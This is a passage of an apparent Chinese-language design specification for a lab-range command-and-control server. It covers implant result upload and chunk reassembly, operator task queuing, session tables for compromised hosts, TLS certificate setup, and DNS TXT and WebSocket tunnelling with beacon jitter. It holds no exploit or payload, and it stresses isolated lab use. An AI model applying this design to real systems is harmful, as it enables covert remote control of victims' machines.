| `completed` / `failed` / `expired` | 再次收到该 `tid` 的结果分片 | — | 不变 | 终态不迁移；按第 6.5 节幂等/拒绝规则响应 |

- 单分片结果（`total=1`）在一次请求内原子完成 `leased → delivered → completed/failed`，对操作端只呈现终态。
- 重投示例（`max_attempts=3`）：第 1 次投递 `attempts=1` → 60 秒无结果 → 回 `pending` → 第 2 次投递 `attempts=2` → 到期后回 `pending` → 第 3 次投递 `attempts=3` → 到期且 `attempts=3 >= 3` → `expired`，不再重投。

## 6. `POST <URI>/result` 与分片重组

鉴权：Bearer；请求体是一条 `result` 信封；`type="result"`，`sid`、`tid` 非空且合法，`rc`（0–4）与 `err` 必填且同属第 1.6 节同一分类。

### 6.1 请求字段

| 字段 | 约束 | 说明 |
| --- | --- | --- |
| `sid` | 已注册且未 `closed` 的 16 位十六进制 | 会话 ID |
| `tid` | 存在且属于该 `sid` 的 16 位十六进制 | 任务 ID；不存在 `404 E_NOT_FOUND`，属于其他 `sid` `401 E_PERM` |
| `seq` / `total` | `1 <= total <= 1024`、`0 <= seq < total`；分片可乱序到达 | 分片序号与总数 |
| `enc` | `utf8`、`b64`；`json` 仅允许 `total=1` | 所有分片必须相同 |
| `data` | `utf8`/`b64` 为字符串，`json` 为任意 JSON 值 | 分片载荷；`b64` 每片独立解码 |
| `rc` | 0–4 | `rc=0` 表示命令成功；`rc≠0` 时任务记 `failed`，回执仍为 200 `ack` |
| `err` | 与 `rc` 同分类的短码 | `rc=0` 必须为 `E_OK`，否则 `400 E_ARG` |
| `ts` | 客户端 Unix 毫秒 | 仅日志与排序 |

### 6.2 单帧完整结果与回执示例

请求（`total=1`，一次提交完整结果；`data` 为 `lab-win01\labuser`，17 字节）：

```json
{
  "v": 1,
  "type": "result",
  "sid": "a1b2c3d4e5f60718",
  "tid": "0f1e2d3c4b5a6978",
  "seq": 0,
  "total": 1,
  "enc": "utf8",
  "ts": 1797897617000,
  "rc": 0,
  "err": "E_OK",
  "data": "lab-win01\\labuser"
}
```

响应 `200` + `ack` 信封：

```json
{
  "v": 1,
  "type": "ack",
  "sid": "a1b2c3d4e5f60718",
  "tid": "0f1e2d3c4b5a6978",
  "seq": 0,
  "total": 1,
  "enc": "json",
  "ts": 1797897617055,
  "data": {"received": true, "task_state": "completed"}
}
```

`ack` 信封固定字段：`type="ack"`、回显 `sid`/`tid`、`seq=0`、`total=1`、`enc="json"`、`ts` 为服务端毫秒、`data` 为对象；其 `data` 形态：

| 情形 | HTTP | `ack.data` | 说明 |
| --- | --- | --- | --- |
| 分片未收齐 | 202 | `{"received_chunks": n, "total": m}` | `n` 为当前已收不重复分片数（1 ≤ n < m），`m = total`；届时任务状态为 `delivered` |
| 全部收齐且 `rc=0` | 200 | `{"received": true, "task_state": "completed"}` | 任务置 `completed`，保存载荷与哈希 |
| 全部收齐且 `rc≠0` | 200 | `{"received": true, "task_state": "failed"}` | 任务置 `failed`，保存 `rc`、`err`、载荷与哈希；回执仍是 200 `ack`，错误在任务状态与 `result` 中体现 |
| 任务 `expired` 后收到结果 | 409 | —（`error` 信封 `E_TIMEOUT`） | 不保存载荷、不改状态 |
| 任务 `completed` / `failed` 后重复到达 | 200 | `{"received": true, "task_state": "<实际状态>"}` | 幂等：不再重组、不覆盖已存结果，记 `WARN` 日志 |

### 6.3 分片上传示例（两片，`enc="b64"`）

载荷为 7 字节 `CSKF` + `LWP`（实际字节 `43 53 4b 46 4c 57 50`），分两片：`seq=0` 传 `CSKF`（Base64 `Q1NLRg==`），`seq=1` 传 `LWP`（Base64 `TFdQ`）。两片除 `data`、`seq` 外其余字段完全相同。

第一片请求：

```json
{
  "v": 1,
  "type": "result",
  "sid": "a1b2c3d4e5f60718",
  "tid": "0f1e2d3c4b5a6978",
  "seq": 0,
  "total": 2,
  "enc": "b64",
  "ts": 1797897617000,
  "rc": 0,
  "err": "E_OK",
  "data": "Q1NLRg=="
}
```

第一片响应 `202`：

```json
{
  "v": 1,
  "type": "ack",
  "sid": "a1b2c3d4e5f60718",
  "tid": "0f1e2d3c4b5a6978",
  "seq": 0,
  "total": 1,
  "enc": "json",
  "ts": 1797897617012,
  "data": {"received_chunks": 1, "total": 2}
}
```

第二片请求：

```json
{
  "v": 1,
  "type": "result",
  "sid": "a1b2c3d4e5f60718",
  "tid": "0f1e2d3c4b5a6978",
  "seq": 1,
  "total": 2,
  "enc": "b64",
  "ts": 1797897617040,
  "rc": 0,
  "err": "E_OK",
  "data": "TFdQ"
}
```

第二片响应 `200`（重组完成；载荷 7 字节，SHA-256 `60007b95080227bbf1aa94f619a08c9cc8c8fa76673f550bee372a9008c94064`）：

```json
{
  "v": 1,
  "type": "ack",
  "sid": "a1b2c3d4e5f60718",
  "tid": "0f1e2d3c4b5a6978",
  "seq": 0,
  "total": 1,
  "enc": "json",
  "ts": 1797897617055,
  "data": {"received": true, "task_state": "completed"}
}
```

`rc≠0` 示例：同一请求改 `"rc": 3, "err": "E_VERIFY"`，响应仍为 `200`，`ack.data` 为 `{"received": true, "task_state": "failed"}`；`GET <URI>/operator/tasks/<TASK_ID>` 显示 `state="failed"`、`rc=3`、`err="E_VERIFY"`。

### 6.4 错误与冲突响应

| 情形 | HTTP | 短码 | 处理 |
| --- | --- | --- | --- |
| 缺少/错误令牌 | 401 | `E_AUTH` | 不读任务 |
| `sid` 未注册或 `closed` | 404 | `E_NOT_FOUND` | — |
| `tid` 不存在 | 404 | `E_NOT_FOUND` | — |
| `tid` 属于其他 `sid` | 401 | `E_PERM` | 带 `WWW-Authenticate`，不泄露任务内容 |
| `type` 不是 `result` | 400 | `E_TYPE` | — |
| 非 JSON/畸形/非 UTF-8 | 400 | `E_JSON` | — |
| `v` 不为 1 | 400 | `E_VERSION` | — |
| `rc`、`err` 缺失、越界或不同分类 | 400 | `E_ARG` | — |
| `data` 类型与 `enc` 不符、`enc` 不支持 | 400 | `E_ARG` | — |
| `b64` 解码失败 | 400 | `E_VERIFY` | — |
| `total < 1`、`total > 1024`、`seq < 0`、`seq >= total`、`enc=json` 且 `total > 1` | 409 | `E_FRAG` | 不建立或丢弃该缓冲 |
| 同一 `(sid, tid)` 已收分片的 `total`、`enc`、`rc`、`err` 与首片不一致 | 409 | `E_FRAG` | 保留原缓冲不覆盖，记日志；首片若来自不同 `type` 同理 |
| 同一 `seq` 已存在且载荷字节不同 | 409 | `E_FRAG` | 保留原缓冲不覆盖 |
| 请求体超过 `<MAX_FRAME>` | 413 | `E_FRAME` | 关闭连接 |
| 重组载荷累计超过 64 MiB | 409 | `E_FRAG` | 丢弃缓冲，任务置 `failed`、`rc=3`、`err="E_FRAG"`、`completed_at=now` |
| 任务 `pending`（从未投递） | 409 | `E_FRAG` | 任务状态不接受结果 |
| 任务 `expired` | 409 | `E_TIMEOUT` | 不保存载荷 |

### 6.5 服务端分片重组规则

- 重组键为 `(sid, tid)`；与 D03 §5 一致：`total`（1–1024）、`seq`（0–total−1）、`enc`、`rc`、`err`、`v`、`type` 必须各片一致；同一 `seq` 重复且载荷字节相同视为幂等重传，不增加 `received_chunks`；载荷字节不同或头部字段不一致按冲突处理（保留首个有效分片集合，返回 `409 E_FRAG`）。
- 乱序到达允许；在 `0..total-1` 全部到齐前不交付、不置 `completed/failed`、不覆盖任务结果；收齐后按 `seq` 升序拼接各片“载荷字节”（`utf8` 为 UTF-8 字节，`b64` 为各片 Base64 解码后的字节，`json` 仅单片时为紧凑 JSON UTF-8 字节），得到总载荷。
- 上限：最多 1024 片；拼接后的总载荷字节数不得超过 64 MiB（`67108864`）；`total` 或 `seq` 越界返回 `409 E_FRAG`，累计超 64 MiB 返回 `409 E_FRAG` 并按 6.4 节将任务置 `failed`。
- 超时：自该 `(sid, tid)` 首个合法分片到达起算 120 秒；到期仍未收齐则删除重组缓冲，任务置 `failed`、`completed_at=now`、`rc=2`、`err="E_TIMEOUT"`，记日志；此后到达的该 `tid` 分片按 `failed` 的幂等规则返回 200 `ack`，不得重新打开缓冲。
- 完整性字段：任务完成后 `result_bytes` 为拼接后的载荷字节数，`result_sha256` 为该字节串的 SHA-256 小写十六进制（64 字符），与客户端发送的 Base64/文本无关。
- 幂等窗口：同一 `(sid, tid)` 进入 `completed`/`failed` 后，重复或迟到分片统一返回 200 `ack`（`task_state` 为实际状态）并忽略载荷；`expired` 后返回 `409 E_TIMEOUT`；不得重复执行任务。

## 7. 操作端与内部任务队列接口

以下四个接口保留为最小集合，与植入体接口共用同一 TLS 监听和 `Authorization: Bearer <AUTH_TOKEN>`，但路径位于 `<URI>/operator/` 下（`/healthz` 在 `<URI>/healthz` 且无需鉴权）。用途：`POST <URI>/operator/tasks` 供 curl 自检与操作端/联调脚本入队任务；`GET <URI>/operator/sessions` 供操作端列出会话、联调脚本确认植入体在线；`GET <URI>/operator/tasks/<TASK_ID>` 供操作端查看任务终态与结果（对应 R-C2X-145 的结果查询、R-C2X-146 的断言）；`GET <URI>/healthz` 供 R-C2X-146 就绪探测与自检第一步。v1 操作端与植入体共用 `<AUTH_TOKEN>`，操作端接口不返回任何令牌与私钥；未来拆分为独立操作员令牌时保持路径与字段不变。

### 7.1 `POST <URI>/operator/tasks`

请求体（JSON 对象）：

| 字段 | 类型 | 必填 | 约束 | 说明 |
| --- | --- | --- | --- | --- |
| `sid` | 字符串 | 是 | 16 位十六进制，会话存在且非 `closed`；`stale` 允许入队 | 目标任务会话 |
| `command` | 字符串 | 是 | 1–128 字符，非空 | 命令名 |
| `args` | 字符串数组 | 否 | 默认 `[]`；最多 32 项，每项 ≤512 字节 | 命令参数 |
| `timeout_s` | 整数 | 否 | 1–3600，默认 30 | 执行超时（秒） |

请求示例：

```json
{
  "sid": "a1b2c3d4e5f60718",
  "command": "whoami",
  "args": [],
  "timeout_s": 30
}
```

响应 `201`（`Location: <URI>/operator/tasks/<TASK_ID>`）：

```json
{"tid": "0f1e2d3c4b5a6978", "state": "pending"}
```

- 每次成功请求生成新的 `tid`（8 字节 CSPRNG 16 位小写十六进制，查重）；任务以 `state=pending`、`attempts=0`、`lease_expires_at=0`、`created_at=now`、`rc=0`、`err="E_OK"` 入队。
- 失败：令牌缺失/错误 `401 E_AUTH`；字段非法/越界 `400 E_ARG`；JSON 畸形 `400 E_JSON`；`v` 非 0 或缺省不报错（该对象无 `v` 字段）；`sid` 不存在或 `closed` `404 E_NOT_FOUND`；请求体超限 `413 E_FRAME`；未知字段忽略。`stale` 会话允许入队，若其后重新活跃则由下一次 `/poll` 取走。

### 7.2 `GET <URI>/operator/sessions`

响应 `200`，返回未 `closed` 的会话（`active` 与 `stale`），按 `last_seen` 降序；`closed` 会话保留在会话表供审计，不在本接口返回：

```json
{
  "v": 1,
  "server_ts": 1797897619000,
  "sessions": [
    {
      "sid": "a1b2c3d4e5f60718",
      "implant_id": "imp-lab-0001",
      "hostname": "lab-win01",
      "username": "labuser",
      "os": "windows",
      "arch": "x64",
      "pid": 4321,
      "remote_addr": "192.0.2.10:51515",
      "first_seen": 1797897600123,
      "last_seen": 1797897617055,
      "state": "active",
      "interval": 30,
      "jitter": 20,
      "last_task_seq": 1
    }
  ]
}
```

`state` 为读取时按 `now - last_seen > 3 × interval × 1000` 计算后的有效状态（`active` 或 `stale`）；`last_task_seq` 为该会话已下发任务计数（从 0 起，每次 `/poll` 成功返回任务加 1）。

### 7.3 `GET <URI>/operator/tasks/<TASK_ID>`

响应 `200`，`task` 为任务表字段全集，`result` 为 `null`（未完成或 `expired`）或结果对象 `{"enc": "...", "data": ...}`（`completed`/`failed` 且已保存载荷时；`data` 为 `utf8` 字符串、`b64` Base64 字符串或 `json` 值）：

```json
{
  "v": 1,
  "server_ts": 1797897619000,
  "task": {
    "tid": "0f1e2d3c4b5a6978",
    "sid": "a1b2c3d4e5f60718",
    "command": "whoami",
    "args": [],
    "state": "completed",
    "attempts": 1,
    "lease_expires_at": 0,
    "created_at": 1797897605000,
    "delivered_at": 1797897617000,
    "completed_at": 1797897617055,
    "rc": 0,
    "err": "E_OK",
    "result_bytes": 17,
    "result_sha256": "038657c4a2f6621eaded33b187e88a5c481f47618ab63db809dd82d817300494"
  },
  "result": {"enc": "utf8", "data": "lab-win01\\labuser"}
}
```

- 未知 `TASK_ID` 或格式不是 16 位小写十六进制：`404 E_NOT_FOUND`；令牌错误：`401 E_AUTH`。
- `result_bytes` 与 `result_sha256` 对应示例载荷 `lab-win01\labuser`（17 字节）；SHA-256 值由 Python 3 `hashlib.sha256(b"lab-win01\\labuser").hexdigest()` 核对。

### 7.4 `GET <URI>/healthz`

无需鉴权；`200`，`Content-Type: application/json; charset=utf-8`：

```json
{"status": "ok", "version": "1.0"}
```

仅表示进程可接受连接与解析配置；不检查数据库、不返回会话数、版本号固定 `1.0`（契约版本）。

## 8. 会话表与任务表字段定义

存储无关：下表是逻辑字段，物理实现可用 SQLite、内存表加 JSON 文件或等价结构；字段名固定为小写下划线，与 API JSON 字段同名（`sid`、`tid` 除外其余不额外改名）。

### 8.1 会话表 `sessions`

| 字段 | 逻辑类型 | 约束 / 默认 | 含义 | 索引 / 唯一键 |
| --- | --- | --- | --- | --- |
| `sid` | TEXT(16) | 非空，`^[0-9a-f]{16}$` | 会话 ID | 主键 |
| `implant_id` | TEXT(64) | 非空，1–64 字符 | 植入体稳定标识 | 唯一索引（同 `implant_id` 只保留一行并复用 `sid`） |
| `hostname` | TEXT(255) | 非空 | 主机名 | — |
| `username` | TEXT(128) | 非空 | 运行用户 | — |
| `os` | TEXT(16) | 非空，小写 | 操作系统 | — |
| `arch` | TEXT(16) | 非空，小写 | CPU 架构 | — |
| `pid` | INTEGER | 非空，≥1 | 进程 ID | — |
| `remote_addr` | TEXT(64) | 非空，`IP:端口` | 最近一次注册/轮询/结果的 TCP 对端 | — |
| `first_seen` | INTEGER | 非空，Unix 毫秒 | 首次注册时间 | — |
| `last_seen` | INTEGER | 非空，Unix 毫秒 | 最近一次有效请求（register/poll/result）时间 | 联合索引 `(state, last_seen)` |
| `state` | TEXT(8) | `active`、`stale`、`closed`；默认 `active` | 会话状态 | 联合索引 `(state, last_seen)` |
| `interval` | INTEGER | 1–86400，单位秒 | 生效信标间隔 | — |
| `jitter` | INTEGER | 0–90，百分比 | 生效抖动 | — |
| `last_task_seq` | INTEGER | 默认 0，单调递增 | 已下发任务计数（每次 `/poll` 成功返回任务加 1），用于操作端关联与去重 | — |
| `last_poll_at` | INTEGER | 默认 0，Unix 毫秒 | 最近一次通过限速检查的 `/poll` 到达时间（内部字段，不对外返回） | — |

- 会话状态规则：`active` 在 `now - last_seen > 3 × interval × 1000` 时转为 `stale`（读取或清理时计算并落盘）；`stale` 收到合法 `register`、`/poll` 或 `/result` 后更新 `last_seen` 并回到 `active`；`active`/`stale` 可由维护操作置为 `closed`（v1 不提供 HTTP 关闭端点）；`closed` 的 `sid` 对 `/poll`、`/result`、`/operator/tasks` 返回 `404 E_NOT_FOUND`，同 `implant_id` 重新 `register` 时复用 `sid` 并恢复 `active`。
- 每次合法 `register`、`/poll`、`/result`（含 202/200）更新 `last_seen=now` 与 `remote_addr`；401/400/404/409/429/413 不更新。

### 8.2 任务表 `tasks`

| 字段 | 逻辑类型 | 约束 / 默认 | 含义 | 索引 / 唯一键 |
| --- | --- | --- | --- | --- |
| `tid` | TEXT(16) | 非空，`^[0-9a-f]{16}$` | 任务 ID | 主键 |
| `sid` | TEXT(16) | 非空，引用 `sessions.sid` | 所属会话 | 联合索引 `(sid, state)` |
| `command` | TEXT(128) | 非空 | 命令名 | — |
| `args` | TEXT(JSON) | 非空，默认 `[]` | 字符串数组的 JSON 文本 | — |
| `state` | TEXT(10) | `pending`、`leased`、`delivered`、`completed`、`failed`、`expired`；默认 `pending` | 任务状态 | 联合索引 `(sid, state)`、`(state, lease_expires_at)` |
| `attempts` | INTEGER | 非空，默认 0，≥0 | 已投递次数（每次 `/poll` 下发加 1） | — |
| `lease_expires_at` | INTEGER | 非空，默认 0，Unix 毫秒 | 租约到期时间；仅 `leased` 时非 0 | 联合索引 `(state, lease_expires_at)` |
| `created_at` | INTEGER | 非空，Unix 毫秒 | 入队时间 | 索引 `(sid, created_at)` |
| `delivered_at` | INTEGER | 非空，默认 0，Unix 毫秒 | 首个合法结果分片到达时间（转 `delivered`） | — |
| `completed_at` | INTEGER | 非空，默认 0，Unix 毫秒 | 进入终态（`completed`/`failed`/`expired`）时间 | — |
| `rc` | INTEGER | 非空，默认 0，0–4 | 结果码；终态时有效 | — |
| `err` | TEXT(16) | 非空，默认 `E_OK` | 结果短码；终态时有效 | — |
| `result_bytes` | INTEGER | 非空，默认 0 | 重组后的载荷字节数 | — |
| `result_sha256` | TEXT(64) | 非空，默认 `""` 或 64 位小写十六进制 | 载荷的 SHA-256 | — |

- 结果载荷单独保存：`results(tid TEXT(16) 主键, enc TEXT(8), data BLOB/TEXT)`，`data` 对 `utf8` 为文本、对 `b64` 为 Base64 字符串、对 `json` 为 JSON 文本；任务表只保存 `result_bytes` 与 `result_sha256`。`GET <URI>/operator/tasks/<TASK_ID>` 的 `result` 字段由该记录生成；任务未完成或 `expired` 时为 `null`。
- 任务 `command`/`args` 仅在 `POST <URI>/operator/tasks` 校验并落库；植入体侧不解释 `command` 语义，只按 `timeout_s` 执行并回传 `rc`/`err`。

## 9. TLS 与自签证书配置

### 9.1 服务端 TLS 参数

- 最低 TLS 1.2，优先 TLS 1.3：`MinVersion = TLS 1.2`、`MaxVersion = TLS 1.3`，ALPN 列表 `["h2", "http/1.1"]`（Go：`tls.Config{MinVersion: tls.VersionTLS12, MaxVersion: tls.VersionTLS13, NextProtos: []string{"h2", "http/1.1"}, Certificates: []tls.Certificate{...}}`）。
- TLS 1.2 只启用 AEAD 前向保密套件（`TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256`、`TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384`、`TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256`、`TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384`、`TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256`、`TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256`）；TLS 1.3 使用默认的 `TLS_AES_128_GCM_SHA256`、`TLS_AES_256_GCM_SHA384`、`TLS_CHACHA20_POLY1305_SHA256`。禁用 SSLv3/TLS 1.0/1.1、RC4、3DES、CBC 套件与压缩。
- TLS 1.3 通过 `supported_versions` 扩展协商并允许回退到双方都支持的 TLS 1.2；服务端不得接受 TLS 1.2 重协商升级到 TLS 1.3，客户端须接受 RFC 8446 的降级保护检查。
- 证书文件：`<TLS_CERT>` 与 `<TLS_KEY>` 只放服务端，`<TLS_KEY>` 权限 POSIX `0600` 或 Windows 仅当前服务账户可读；`<TLS_CA>` 只分发给靶场测试客户端用于校验，不放入仓库、不写日志、不进抓包归档。

### 9.2 自签 CA 与服务端证书用途

- 实验 CA（`<TLS_CA>` 与其私钥 `<TLS_CA>.key`）：自签 X.509 v3 根，`BasicConstraints: critical, CA:TRUE, pathlen:0`、`KeyUsage: critical, keyCertSign, cRLSign`；只用于隔离靶场签发服务端证书，测试结束后删除或离线封存，不导入系统信任库长期使用。
- 服务端证书（`<TLS_CERT>` 与 `<TLS_KEY>`）：由实验 CA 签发，`CN=<C2_HOST>`、`subjectAltName=DNS:<C2_HOST>`（若 `<C2_HOST>` 是 IP 字面量则写 `IP:<C2_HOST>`）、`BasicConstraints: critical, CA:FALSE`、`KeyUsage: critical, digitalSignature, keyEncipherment`、`ExtendedKeyUsage: serverAuth`；有效期建议 ≤825 天。客户端以 `<TLS_CA>` 校验证书链并校验主机名（SNI 与证书 SAN 含 `<C2_HOST>`）。
- 证书内容只使用靶场占位主机名（如 `<C2_HOST>` 解析出的内网名或 `127.0.0.1`），不得写真实域名；证书与私钥均不提交。

### 9.3 客户端校验与 `tls_pin_sha256`

- 客户端证书校验二选一或同时启用，至少启用一项：
  1. 证书链校验：以 `<TLS_CA>`（配置字段 `tls_ca` / `CSKF_TLS_CA`）作为信任锚验证服务端证书链、有效期与主机名；
  2. 固定指纹：配置 `tls_pin_sha256`（`CSKF_TLS_PIN_SHA256`）为服务端叶证书 DER 编码的 SHA-256，64 位小写十六进制（由 `openssl x509 -noout -fingerprint -sha256` 输出去掉冒号并转小写得到）；握手后计算对端叶证书 DER 摘要并做恒定时间比较，不匹配返回 `E_VERIFY` 并终止连接。
- 两项都配置时必须同时通过；`tls_ca` 与 `tls_pin_sha256` 都为空且 `insecure=false` 时客户端应直接报配置错误（`E_ARG`），不得静默跳过校验。
- `openssl x509 -noout -fingerprint -sha256` 的输出形如 `sha256 Fingerprint=AB:CD:...`（大写、冒号分隔）；去掉前缀与冒号后转小写即得到 `tls_pin_sha256`。`tls_pin_sha256` 只固定服务端叶证书；CA 轮换或证书重签后须同步更新。

### 9.4 禁止关闭校验与 `insecure` 例外

- 真实环境、共享网络或任何非隔离环境禁止关闭证书校验（`insecure=true`、`-k`、`VerifyPeer=false` 等）；RFC 6750 要求 Bearer 令牌始终经 TLS 传输并校验证书链，丢失校验即可被中间人窃取 `<AUTH_TOKEN>`。
- 仅隔离靶场在无法导入 `<TLS_CA>` 时可显式设置 `insecure=true`（JSON `insecure` / `CSKF_INSECURE=true`，curl 用 `-k`），且必须同时满足：监听与客户端都在回环或专用隔离网段、使用一次性 `<AUTH_TOKEN>`、测试后轮换令牌并删除证书。风险：中间人可读取 Bearer 令牌、伪造 `task` 指令、篡改或重放 `result`、以 `401`/`429` 干扰测试；该配置不得进入生产模板、镜像或默认值。

### 9.5 生成实验 CA 与服务端证书（OpenSSL 3.x）

以下命令的选项取自 OpenSSL 3.0 手册（`openssl-req`、`openssl-x509`），在 OpenSSL 3.5.7 上按“生成 CA → 生成 CSR → 签发 → 校验”流程做过语法与文件生成核对（临时目录随即删除，未保留证书）；`<TLS_CA>.key`、`<TLS_CA>.srl`、`<TLS_CERT>.csr` 由占位路径加后缀得到，不新增占位符。`-noenc` 表示不加密私钥（`-nodes` 自 OpenSSL 3.0 起已废弃）；`-addext` 仅在 `openssl req` 可用，`openssl x509` 不提供，因此签发时用 `-copy_extensions copy` 把 CSR 里的 SAN 等扩展复制进证书。

```bash
# 1) 实验 CA：自签根证书与私钥（<TLS_CA>.key 为 CA 私钥，仅签发时使用）
openssl req -x509 -newkey rsa:2048 -sha256 -days 3650 -noenc \
  -keyout "<TLS_CA>.key" -out "<TLS_CA>" \
  -subj "/CN=CSKF Lab Root CA" \
  -addext "basicConstraints=critical,CA:TRUE,pathlen:0" \
  -addext "keyUsage=critical,keyCertSign,cRLSign"

# 2) 服务端密钥与 CSR；<C2_HOST> 为 IP 时把 DNS:<C2_HOST> 改为 IP:<C2_HOST>
openssl req -new -newkey rsa:2048 -sha256 -noenc \
  -keyout "<TLS_KEY>" -out "<TLS_CERT>.csr" \
  -subj "/CN=<C2_HOST>" \
  -addext "basicConstraints=critical,CA:FALSE" \
  -addext "keyUsage=critical,digitalSignature,keyEncipherment" \
  -addext "extendedKeyUsage=serverAuth" \
  -addext "subjectAltName=DNS:<C2_HOST>"

# 3) 用实验 CA 签发服务端证书（生成 <TLS_CA>.srl 序列号文件）
openssl x509 -req -in "<TLS_CERT>.csr" -sha256 -days 825 \
  -CA "<TLS_CA>" -CAkey "<TLS_CA>.key" -CAcreateserial \
  -copy_extensions copy -out "<TLS_CERT>"

# 4) 校验链与服务器用途，并输出指纹供 tls_pin_sha256 使用
openssl verify -CAfile "<TLS_CA>" -purpose sslserver "<TLS_CERT>"
openssl x509 -in "<TLS_CERT>" -noout -subject -fingerprint -sha256
```

预期输出：第 4 步首行 `<TLS_CERT>: OK`；指纹行为 `sha256 Fingerprint=<大写冒号分隔十六进制>`。失败分支：`verify` 返回非零表示链或用途不符（退出码 3，`E_VERIFY` 语义）；私钥文件权限过宽或路径不可写按权限/参数错误处理。证书生成后仅在隔离靶场分发 `<TLS_CA>`，不要分发 `<TLS_CA>.key` 与 `<TLS_KEY>`。

## 10. DNS 与 WebSocket 对应语义映射

DNS 与 WebSocket 只改变信封的承载与分片方式，**字段仍按 D03 信封与本文各端点的 `data` 结构**；两者都是语义映射，不声称与 Sliver、Caldera 或其它框架的线缆格式兼容。编码细节（Base32 字母表、填充、标签布局）按 D03 §4.3 与 R-C2X-61/96 的分片规则执行。

### 10.1 DNS 通道语义映射

- 记录类型：客户端上行（`register`、`beacon`、`result`）以 TXT 查询名承载编码后的信封分片；服务端下行（注册响应、`task`、`ack`、`error`）以 TXT 应答承载。D03 允许的 A 记录承载仅用于短确认，任务与结果一律使用 TXT，避免把 4 字节 A 记录当作完整载荷。
- 编码与分片：先把信封序列化为紧凑 UTF-8 JSON 字节，再按 D03 §4.3 用 Base32（RFC 4648 §6，字母表 `A–Z2–7`，标签内统一小写、可省略 `=` 填充）编码；按 D03 的 `seq`/`total` 与 `<MAX_CHUNK>` 分片，一片一个查询名或一个应答分片。接收方先按标签重组出信封 JSON，再按 `(sid, tid)` 与 `seq` 校验；DNS 重传导致的重复 `seq` 按第 6.5 节幂等处理。
- 长度限制（RFC 1035）：单个标签 ≤63 字节，完整域名 ≤255 字节（含后缀）；TXT 的每个 `<character-string>` 内容 ≤255 字节（前置 1 字节长度，共 256 字节），一条 TXT RDATA 可含多个字符串；不含 EDNS0 时 UDP 应答 ≤512 字节，超出置 TC 位并改用 TCP 53（2 字节大端长度前缀）。分片大小必须同时满足 `<MAX_CHUNK>` 与这些上限。
- 动态应答 TTL 建议为 0（或 ≤5 秒的短 TTL），避免递归解析器缓存旧任务或旧空应答；具体 TTL 值由 D03 与 R-C2X-61/96 写卡时锁定。
- 轮询间隔：与 HTTP 相同，`interval ± jitter` 秒发一轮 `beacon`；同一 `sid` 的查询频率低于 `poll_min_gap_s` 或超配额时按 `E_RATE_LIMIT` 语义处理，DNS 无 429 状态码，由服务端按 D03 约定返回空应答/`REFUSED` 并记 `WARN` 日志，客户端指数退避。
- 无 204 概念：无任务时按 D03 约定返回 **空 TXT**（不含 TXT 记录或单个零长度 TXT 字符串）或 **NXDOMAIN**（RCODE=3），客户端把两者都视为“本轮无任务”，等待下一轮；不得把 `SERVFAIL`（RCODE=2）当作无任务。

| HTTP 语义 | DNS 映射 |
| --- | --- |
| `POST /register` JSON 对象 | 首轮 TXT 查询名携带按 D03 编码的 register JSON（含 `implant_id` 等字段）；TXT 应答返回 register 响应 JSON（`v/sid/interval/jitter/max_frame/server_ts/lease_seconds`）；`sid` 格式与复用策略同 HTTP |
| `POST /poll` + `beacon` 信封 | TXT 查询名携带 `beacon` 信封分片；有任务时 TXT 应答返回 `task` 信封分片（按 `seq` 多次查询取齐），无任务按上条空应答；无长轮询 `wait`，客户端按 `interval ± jitter` 周期查询 |
| `POST /result` + `result` 信封 | TXT 查询名按 `seq`/`total` 携带各分片；每个分片应答的 TXT 携带对应 `ack` 信封：未收齐 `data={"received_chunks":n,"total":m}`（等价 202），收齐 `data={"received":true,"task_state":"completed"|"failed"}`（等价 200）；`rc≠0` 同样以 `task_state="failed"` 回执 |
| 错误 `error` 信封 | `E_AUTH`/`E_PERM`、`E_NOT_FOUND` 可分别映射为 `REFUSED`（RCODE=5）、`NXDOMAIN`（RCODE=3）；其余错误（`E_ARG`、`E_FRAG`、`E_RATE_LIMIT`、`E_INTERNAL` 等）在 TXT 应答中返回 `error` 信封（顶层 `rc`/`err`，`data` 为说明字符串）；客户端以 `err` 为准，RCODE 仅作辅助 |
| 204 / 429 / 413 状态码 | 不存在 HTTP 状态码；204 语义见空应答/NXDOMAIN，429 语义见限流退避，413 语义由超长被拒绝/`E_FRAME` 在应答中表达 |

### 10.2 WebSocket 语义映射

- 握手：`GET <URI>/ws HTTP/1.1`，`Host: <C2_HOST>:<C2_PORT>`，`Upgrade: websocket`，`Connection: Upgrade`，`Sec-WebSocket-Key: <16 字节随机数的 Base64>`，`Sec-WebSocket-Version: 13`，可选 `Authorization: Bearer <AUTH_TOKEN>`。服务端成功返回 `101 Switching Protocols`、`Upgrade: websocket`、`Connection: Upgrade` 与按 RFC 6455 §4.2.2 计算的 `Sec-WebSocket-Accept`；其它状态码表示握手未完成。`/ws` 仅支持 HTTP/1.1 Upgrade（不支持 HTTP/2 Extended CONNECT）。
- 鉴权两种方式：
  1. 握手请求带 `Authorization: Bearer <AUTH_TOKEN>`：按第 1.4 节校验，失败在升级前返回 HTTP `401` + `WWW-Authenticate` + `error` 信封 `E_AUTH`；
  2. 握手不带 `Authorization`：服务端可先接受 `101`，要求连接建立后 10 秒内发送首帧——文本帧内容为 register JSON 对象（字段同第 3.1 节，且必须带 `"token":"<AUTH_TOKEN>"`）；服务端校验令牌并处理注册，成功则以一条文本帧返回 register 响应 JSON（字段同 3.2），失败/超时/首帧不是合法 register 时发送 `error` 信封后以关闭码 `1008` 关闭连接。
  - 握手已带有效 `Authorization` 时，首条业务消息仍应是 register JSON 对象（可省略 `token`），服务端以 register 响应 JSON 文本帧回复；在收到 register 之前，其他类型或带 `sid` 的信封一律返回 `error` 信封 `E_AUTH`/`E_ARG`。
- 帧承载：文本帧（opcode `0x1`）载荷是一条完整信封的 UTF-8 JSON，等价 HTTP 请求/响应体；二进制帧（opcode `0x2`）载荷是 4 字节大端长度 `N` + `N` 字节 UTF-8 信封 JSON（与 D03 传输层帧相同，一条二进制消息可按 D03 §2.2 顺序承载一条或多条完整帧）。服务端统一以文本帧发送信封；客户端两种均可发送，服务端均接受。客户端到服务端的帧必须掩码（RFC 6455 §5.1），服务端帧不得掩码；违规（未掩码、RSV 位非 0、未知 opcode、文本帧非法 UTF-8、非法长度前缀）按 `1002`（文本 UTF-8 用 `1007`）关闭。单条消息载荷超过 `<MAX_FRAME>` 时以 `1009` 关闭并记 `E_FRAME` 日志。
